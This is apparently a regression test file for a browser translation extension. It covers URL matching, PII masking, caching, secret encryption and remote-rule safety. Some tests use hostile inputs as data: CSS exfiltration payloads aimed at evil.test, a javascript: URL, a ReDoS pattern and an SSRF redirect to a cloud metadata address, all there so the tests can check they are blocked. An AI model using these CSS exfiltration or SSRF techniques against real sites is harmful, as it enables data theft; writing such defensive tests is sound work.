import { describe, it } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";

import { maskPiiText, restorePiiText } from "../../shared/pii-guard.ts";
import { maskMtGlossaryBatch, parseGlossaryCsv, restoreMtGlossaryBatch } from "../../shared/ai-experts.ts";
import { mergeConfig } from "../../shared/constants.ts";
import { isDangerousRuleCss, matchUrlPattern, globToRegExp } from "../../shared/site-rules-core.ts";
import { BUILTIN_SITE_RULES, getGeneratedRulesForUrl, resolveMergedSiteRule } from "../../shared/site-rules.ts";
import { refreshRemoteRulesNow, sanitizeRemoteCss } from "../../background/remote-rules.ts";
import {
  buildLlmPrompts,
  createIncrementalBatchParser,
  decodeCompactPlaceholders,
  encodeCompactPlaceholders,
} from "../../background/llm-client.ts";
import { computeTranslationVariant, translateTextsWithMeta } from "../../background/providers.ts";
import { decryptConfigSecrets, decryptSecret, encryptConfigSecrets, encryptSecret } from "../../background/crypto.ts";
import { translateCustomHttp } from "../../background/mt-simple-adapters.ts";
import { clearAllCache, getCacheStats, queryParagraphCacheBatch, setParagraphCacheBatch } from "../../background/cache.ts";
import { TranslationCache } from "../../content/translation-cache.ts";
import { BatchDispatcher } from "../../content/batch-dispatcher.ts";
import { stripPlaceholderTags } from "../../content/inline-serializer.ts";
import { applyUnlockActions, clearClampTargets } from "../../content/layout-unlocker.ts";
import { isExcludedElement } from "../../content/dom-rules-filter.ts";
import { extractLightweightPageContext, mainContentScore } from "../../content/readability.ts";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(__dirname, "../..");

describe("Deep audit security, reliability, and modularization regression tests", () => {
  it("matchUrlPattern handles bare host:port, *.host:port, rejects javascript: on *://*/*, and avoids ReDoS", () => {
    assert.equal(matchUrlPattern("http://localhost:3000/app", ["localhost:3000"]), true);
    assert.equal(matchUrlPattern("http://localhost:4000/app", ["localhost:3000"]), false);
    assert.equal(matchUrlPattern("https://example.com:8080/foo", ["example.com:8080"]), true);
    assert.equal(matchUrlPattern("https://sub.example.com:8080/foo", ["*.example.com:8080"]), true);
    assert.equal(matchUrlPattern("https://sub.example.com/foo", ["*.example.com:8080"]), false);
    assert.equal(matchUrlPattern("javascript:alert(1)", ["*://*/*"]), false);
    assert.equal(matchUrlPattern("javascript:alert(1)", ["<all_urls>"]), false);

    // Multi-wildcard ReDoS guard: must complete in milliseconds
    const t0 = performance.now();
    const evilPat = "*a*a*a*a*a*a*a*a*a*a*a*b";
    const longUrl = "https://example.com/" + "a".repeat(80);
    assert.equal(matchUrlPattern(longUrl, [evilPat]), false);
    const re = globToRegExp(evilPat);
    assert.equal(re.test(longUrl), false);
    assert.ok(performance.now() - t0 < 100, "Multi-wildcard matching must not suffer catastrophic backtracking");
  });

  it("shared/site-rules.js host-indexed lookup returns matching rules with 0 empty shells or excluded video/PDF rules", () => {
    const ghRules = getGeneratedRulesForUrl("https://github.com/org/repo");
    assert.ok(ghRules.some((r) => r.id === "github"));
    for (const r of BUILTIN_SITE_RULES) {
      assert.notEqual(r.id, "peacocktv");
      assert.notEqual(r.id, "common.pdfWebPage");
      assert.notEqual(r.id, "htmlLangFirst");
      const behaviorKeys = Object.keys(r).filter(
        (k) => !["id", "matches", "excludeMatches", "selectorMatches"].includes(k),
      );
      assert.ok(behaviorKeys.length > 0, `Rule ${r.id} must have at least one behavioral field`);
    }
  });

  it("pii-guard captures parenthesized phone numbers intact, skips order numbers & URL userinfo, and catches modern tokens", () => {
    const { maskedText: mPhone, tokens: tPhone } = maskPiiText("Call (415) 555-0199 now");
    assert.ok(!mPhone.includes("(415)"), `Expected full phone masked, got: ${mPhone}`);
    assert.ok(!mPhone.includes("([[PII_PHONE"), `Leading parenthesis must not orphan: ${mPhone}`);
    assert.equal(restorePiiText(mPhone, tPhone), "Call (415) 555-0199 now");

    const { maskedText: mOrder } = maskPiiText("Order #2024-0512-9988 shipped");
    assert.equal(mOrder, "Order #2024-0512-9988 shipped");

    const { maskedText: mUrl } = maskPiiText("Visit https://user@example.com/path");
    assert.equal(mUrl, "Visit https://user@example.com/path");

    const { maskedText: mTokens } = maskPiiText("gho_1234567890abcdef1234567890abcdef and glpat-abcdef1234567890abcd");
    assert.ok(!mTokens.includes("gho_1234567890"));
    assert.ok(!mTokens.includes("glpat-abcdef1234"));
  });

  it("parseGlossaryCsv handles multiple leading spaces before quoted fields cleanly", () => {
    const rows = parseGlossaryCsv('foo,  "bar,baz"\n  "spaced" , "val" ');
    assert.deepEqual(rows, [
      { source: "foo", target: "bar,baz" },
      { source: "spaced", target: "val" },
    ]);
  });

  it("mergeConfig falls back to google-free when activeProvider is invalid", () => {
    const cfg = mergeConfig({ activeProvider: "nonexistent-provider-id" });
    assert.equal(cfg.activeProvider, "google-free");
  });

  it("sanitizeRemoteCss preserves safe string globalStyles and blocks CSS escape / comment / image-set exfiltration", () => {
    const cleaned = sanitizeRemoteCss({
      id: "remote-test",
      matches: ["example.com"],
      injectedCss: [
        ".safe { color: red; }",
        ".evil1 { background: \\75 rl(https://evil.test/leak); }",
        ".evil2 { background: url(/*comment*/https://evil.test/leak); }",
        ".evil3 { background: image-set('https://evil.test/leak' 1x); }",
        "@\\69 mport 'https://evil.test/x.css';",
      ],
      globalStyles: {
        ".card": "overflow: visible;",
        ".bad": "background: url(https://evil.test/x);",
      },
    });
    assert.deepEqual(cleaned.injectedCss, [".safe { color: red; }"]);
    assert.deepEqual(cleaned.globalStyles, { ".card": "overflow: visible;" });
  });

  it("createIncrementalBatchParser tolerates trailing spaces after %%% and inline trailing [[end]]", () => {
    const sepItems = [];
    const sepParser = createIncrementalBatchParser(2, {
      mode: "sep",
      onItem: (idx, text) => sepItems.push([idx, text]),
    });
    sepParser.finalize("第一段\n%%%   \n第二段");
    assert.deepEqual(sepItems, [
      [0, "第一段"],
      [1, "第二段"],
    ]);

    const markParser = createIncrementalBatchParser(2, { mode: "markers" });
    markParser.finalize("[[p0]]\n第一段\n[[p1]]\n第二段[[end]]");
    assert.deepEqual(markParser.getItems(), ["第一段", "第二段"]);
  });

  it("computeTranslationVariant includes temperature, batchPrompt, and deployment", () => {
    const baseCfg = mergeConfig({
      providers: {
        openai: { model: "gpt-4o-mini", temperature: 0 },
      },
    });
    const v1 = computeTranslationVariant(baseCfg, "https://example.com/", null, "openai");
    const v2 = computeTranslationVariant(
      mergeConfig({ providers: { openai: { model: "gpt-4o-mini", temperature: 0.7 } } }),
      "https://example.com/",
      null,
      "openai",
    );
    const v3 = computeTranslationVariant(
      mergeConfig({ providers: { openai: { model: "gpt-4o-mini", batchPrompt: "Custom {{to}} {{text}}" } } }),
      "https://example.com/",
      null,
      "openai",
    );
    assert.notEqual(v1, v2);
    assert.notEqual(v1, v3);
  });

  it("cache clearAllCache resets clearingPromise properly across repeated calls", async () => {
    await clearAllCache();
    await setParagraphCacheBatch({
      service: "mock",
      from: "en",
      to: "zh-CN",
      variant: "audit-v1",
      entries: [{ text: "Test repeat clear", translatedText: "测试重复清理" }],
    });
    const [hit] = await queryParagraphCacheBatch({
      service: "mock",
      from: "en",
      to: "zh-CN",
      variant: "audit-v1",
      texts: ["Test repeat clear"],
      maxAgeDays: 30,
    });
    assert.equal(hit?.translatedText, "测试重复清理");
    await clearAllCache();
    assert.equal((await getCacheStats()).entries, 0);
  });

  it("TranslationCache key isolates sourceLanguage & aiRefined, and BatchDispatcher settles promises on abortAll()", async () => {
    const cache = new TranslationCache();
    const k1 = cache.buildKeyPrefix({ providerId: "openai", sourceLanguage: "auto", targetLanguage: "zh-CN", aiRefinedEnabled: false });
    const k2 = cache.buildKeyPrefix({ providerId: "openai", sourceLanguage: "ja", targetLanguage: "zh-CN", aiRefinedEnabled: false });
    const k3 = cache.buildKeyPrefix({ providerId: "openai", sourceLanguage: "auto", targetLanguage: "zh-CN", aiRefinedEnabled: true });
    assert.notEqual(k1, k2);
    assert.notEqual(k1, k3);

    // Mock chrome.runtime.connect where local port.disconnect() does NOT fire onDisconnect (real Chrome behavior)
    const prevChrome = globalThis.chrome;
    let disconnected = false;
    globalThis.chrome = {
      runtime: {
        connect: () => ({
          onMessage: { addListener: () => {} },
          onDisconnect: { addListener: () => {} },
          postMessage: () => {},
          disconnect: () => {
            disconnected = true;
          },
        }),
      },
    };
    try {
      const dispatcher = new BatchDispatcher();
      const pending = dispatcher.sendBatch({ rpcCall: async () => ({}) }, { texts: ["Hello"] });
      dispatcher.abortAll();
      await assert.rejects(pending, /aborted/i);
      assert.equal(disconnected, true);
      assert.equal(dispatcher.activePorts.size, 0);
    } finally {
      globalThis.chrome = prevChrome;
    }
  });

  it("stripPlaceholderTags preserves literal </span> in plain technical prose when no tagMap or placeholders exist", () => {
    assert.equal(stripPlaceholderTags("Close the tag with </span> or </a>."), "Close the tag with </span> or </a>.");
    assert.equal(stripPlaceholderTags('<span id="0">Hello</span> world', { hasTagMap: true }), "Hello world");
  });

  it("readability mainContentScore ignores <script> / <style> / [hidden] text", () => {
    const scriptNode = { nodeType: 1, tagName: "SCRIPT", textContent: "window.__NEXT_DATA__=" + "x".repeat(5000), childNodes: [] };
    const proseNode = { nodeType: 1, tagName: "P", textContent: "Actual short prose.", childNodes: [{ nodeType: 3, nodeValue: "Actual short prose." }] };
    const container = {
      nodeType: 1,
      tagName: "DIV",
      childNodes: [scriptNode, proseNode],
      matches: () => false,
    };
    const score = mainContentScore(container);
    assert.ok(score < 100, `Script text must not inflate mainContentScore, got ${score}`);
  });

  it("content/styles.css preserves inherited --bf-target-color inside Open Shadow DOMs and extracted UI CSS exists", () => {
    const css = fs.readFileSync(path.join(ROOT, "content/styles.css"), "utf8");
    const hostBlock = css.slice(0, css.indexOf("html[data-bf-color-scheme"));
    assert.equal(hostBlock.includes(":host") && /--bf-target-color\s*:/.test(hostBlock), false, ":host must not clobber inherited --bf-target-color");
    assert.equal(fs.existsSync(path.join(ROOT, "options/options.css")), true);
    assert.equal(fs.existsSync(path.join(ROOT, "popup/popup.css")), true);
    assert.equal(fs.existsSync(path.join(ROOT, "sidepanel/sidepanel.css")), true);
  });

  it("mergeSiteRules preserves GENERAL_RULE safety baselines while honoring explicit remove* keys", () => {
    const ghRule = resolveMergedSiteRule("https://github.com/org/repo");
    assert.ok(ghRule.mutationExcludeSelectors.includes("[data-bf-translated]"), "github must not wipe [data-bf-translated]");
    assert.ok(ghRule.excludeSelectors.includes(".notranslate"), "github must preserve .notranslate baseline");
    const kaggleRule = resolveMergedSiteRule("https://www.kaggle.com/code");
    assert.ok(kaggleRule.excludeTags.includes("PRE"), "kaggle must preserve PRE baseline");
    assert.ok(kaggleRule.excludeTags.includes("CODE"), "kaggle must preserve CODE baseline");
    const shopeeRule = resolveMergedSiteRule("https://shopee.tw/item/1");
    assert.equal(shopeeRule.excludeTags.includes("PRE"), false, "explicit removeExcludeTags must still remove PRE");
  });

  it("crypto v2 binds AAD to providerId:field (blocks ciphertext swapping) and stays backward-compatible with v1", async () => {
    const v1Cipher = await encryptSecret("legacy-secret", "pw123");
    assert.equal(await decryptSecret(v1Cipher, "pw123"), "legacy-secret");

    const cfg = mergeConfig({
      providers: {
        openai: { apiKey: "sk-openai-secret" },
        deepseek: { apiKey: "sk-deepseek-secret" },
      },
    });
    const enc = await encryptConfigSecrets(cfg, "strong-pass");
    assert.ok(enc.providers.openai.apiKey.startsWith("bf_aes_v2_"));
    const dec = await decryptConfigSecrets(enc, "strong-pass");
    assert.equal(dec.providers.openai.apiKey, "sk-openai-secret");
    assert.equal(dec.providers.deepseek.apiKey, "sk-deepseek-secret");

    // Cross-field ciphertext swap must fail AAD authentication
    const tampered = structuredClone(enc);
    tampered.providers.deepseek.apiKey = tampered.providers.openai.apiKey;
    await assert.rejects(decryptConfigSecrets(tampered, "strong-pass"), /解密失败/);
  });

  it("remote-rules blocks SSRF redirect targets and custom-http rejects disallowed HTTP methods", async () => {
    const res = await refreshRemoteRulesNow(
      { remoteRules: { enabled: true, url: "https://rules.example.com/feed.json" } },
      async () => ({
        ok: true,
        status: 200,
        url: "http://169.254.169.254/latest/meta-data/",
        text: async () => "[]",
      }),
    );
    assert.match(res.error, /SSRF|not allowed/i);
    assert.deepEqual(res.rules, []);

    await assert.rejects(
      translateCustomHttp({ url: "https://api.example.com/tr", method: "DELETE" }, ["hi"]),
      /not allowed/i,
    );
    assert.equal(isDangerousRuleCss("background: \\75 rl(https://evil.test/x);"), true);
    assert.equal(isDangerousRuleCss("overflow: visible;"), false);
  });

  it("layout-unlocker reference-counts shared ancestors across sibling records", () => {
    const attrs = new Map();
    const sharedParent = {
      isConnected: true,
      setAttribute: (k, v) => attrs.set(k, v),
      removeAttribute: (k) => attrs.delete(k),
      hasAttribute: (k) => attrs.has(k),
    };
    const rec1 = { el: { isConnected: true, removeAttribute: () => {} } };
    const rec2 = { el: { isConnected: true, removeAttribute: () => {} } };

    applyUnlockActions(rec1, [{ el: sharedParent, attr: "data-bf-height-unlocked" }]);
    applyUnlockActions(rec2, [{ el: sharedParent, attr: "data-bf-height-unlocked" }]);
    assert.equal(attrs.get("data-bf-height-unlocked"), "1");

    clearClampTargets(rec1);
    assert.equal(attrs.get("data-bf-height-unlocked"), "1", "Shared parent must stay unlocked while rec2 is active");

    clearClampTargets(rec2);
    assert.equal(attrs.has("data-bf-height-unlocked"), false, "Shared parent unlocks cleanly once last sibling clears");
  });

  it("isExcludedElement pierces Open Shadow DOM host boundaries for .notranslate exclusions", () => {
    const hostEl = {
      nodeType: 1,
      tagName: "CUSTOM-CARD",
      classList: { contains: (c) => c === "notranslate" },
      getAttribute: () => null,
      closest: () => null,
      matches: () => false,
      getRootNode: () => ({}),
    };
    const innerP = {
      nodeType: 1,
      tagName: "P",
      classList: { contains: () => false },
      getAttribute: () => null,
      closest: () => null,
      matches: () => false,
      getRootNode: () => ({ host: hostEl }),
    };
    assert.equal(isExcludedElement(innerP), true);
  });

  it("MT glossary protection applies user glossaries to non-LLM MT engines (Google/Mock) & restores fuzzy placeholders", async () => {
    const entries = [
      { source: "Open Translate", target: "开放翻译" },
      { source: "Transformer", target: "变换器架构" },
    ];
    const masked = maskMtGlossaryBatch(
      ['Learn <span id="0">Open Translate</span> and Transformer in <span id="1" translate="no">Transformer</span>.'],
      entries,
    );
    assert.equal(masked.hasAny, true);
    assert.ok(masked.maskedTexts[0].includes("[[TERM_0]]"));
    assert.ok(masked.maskedTexts[0].includes("[[TERM_1]]"));
    // translate="no" atomic span must NOT be modified
    assert.ok(masked.maskedTexts[0].includes('<span id="1" translate="no">Transformer</span>'));

    // Fuzzy MT bracket alteration restoration
    const restored = restoreMtGlossaryBatch(
      ['学习 <span id="0">[TERM 0]</span> 与 【TERM_1】 在 <span id="1" translate="no">Transformer</span>'],
      masked.tokenLists,
    );
    assert.equal(
      restored[0],
      '学习 <span id="0">开放翻译</span> 与 变换器架构 在 <span id="1" translate="no">Transformer</span>',
    );

    // End-to-end non-LLM provider translation with glossary + per-provider PermitGate failover hook
    const permittedProviders = [];
    const cfg = mergeConfig({
      enableMtGlossaries: true,
      glossary: [{ source: "Open Translate", target: "开放翻译" }],
    });
    const res = await translateTextsWithMeta(["Welcome to Open Translate today"], cfg, {
      providerId: "mock",
      to: "zh-CN",
      runWithPermit: async (pid, fn) => {
        permittedProviders.push(pid);
        return fn();
      },
    });
    assert.deepEqual(permittedProviders, ["mock"]);
    assert.ok(res.translations[0].includes("开放翻译"), `Expected MT glossary restoration, got: ${res.translations[0]}`);
  });

  it("zero-cost lightweight page context, scene-specific prompts, and compact {N}...{/} placeholder codec work cleanly", () => {
    const fakeDoc = {
      title: "Distributed Consensus in Raft",
      body: {
        nodeType: 1,
        tagName: "BODY",
        matches: () => false,
        hasAttribute: () => false,
        children: [
          { nodeType: 1, tagName: "SCRIPT", textContent: "window.__NEXT_DATA__ = 123456", matches: () => false, hasAttribute: () => false, children: [] },
          { nodeType: 1, tagName: "P", textContent: "Raft is a consensus algorithm designed to be easy to understand and equivalent to Paxos in fault tolerance.", matches: () => false, hasAttribute: () => false, children: [] },
        ],
      },
    };
    const pageCtx = extractLightweightPageContext(fakeDoc, [fakeDoc.body]);
    assert.equal(pageCtx.title, "Distributed Consensus in Raft");
    assert.ok(pageCtx.summary.includes("Raft is a consensus algorithm"));
    assert.ok(!pageCtx.summary.includes("__NEXT_DATA__"));

    const webPrompt = buildLlmPrompts(["Leader election starts here."], {}, {
      from: "en",
      to: "zh-CN",
      scene: "webpage",
      pageContext: pageCtx,
    });
    assert.ok(webPrompt.systemPrompt.includes("Distributed Consensus in Raft"));
    assert.ok(webPrompt.systemPrompt.includes("Raft is a consensus algorithm"));

    const selPrompt = buildLlmPrompts(["ephemeral"], {}, { from: "en", to: "zh-CN", scene: "selection" });
    assert.match(selPrompt.systemPrompt, /selected excerpt/i);

    const inputPrompt = buildLlmPrompts(["明天见"], {}, { from: "zh-CN", to: "en", scene: "inputBox" });
    assert.match(inputPrompt.systemPrompt, /draft input/i);

    // Compact placeholder round-trip + unmatched frame unwrapping
    const origHtml = 'Click <span id="0">the docs</span> and <span id="1" translate="no"></span>.';
    const compact = encodeCompactPlaceholders(origHtml);
    assert.equal(compact, "Click {0}the docs{/} and {1/}.");
    assert.equal(decodeCompactPlaceholders("点击 {0}文档{/} 与 {1/}。", origHtml), '点击 <span id="0">文档</span> 与 <span id="1" translate="no"></span>。');
    assert.equal(decodeCompactPlaceholders("点击 {0}未闭合文档 与 {/} {1/}。", origHtml), '点击 <span id="0">未闭合文档 与 </span> <span id="1" translate="no"></span>。');
    assert.equal(decodeCompactPlaceholders("点击 {0}孤立开头 与 {1/}。", origHtml), '点击 孤立开头 与 <span id="1" translate="no"></span>。');
  });
});
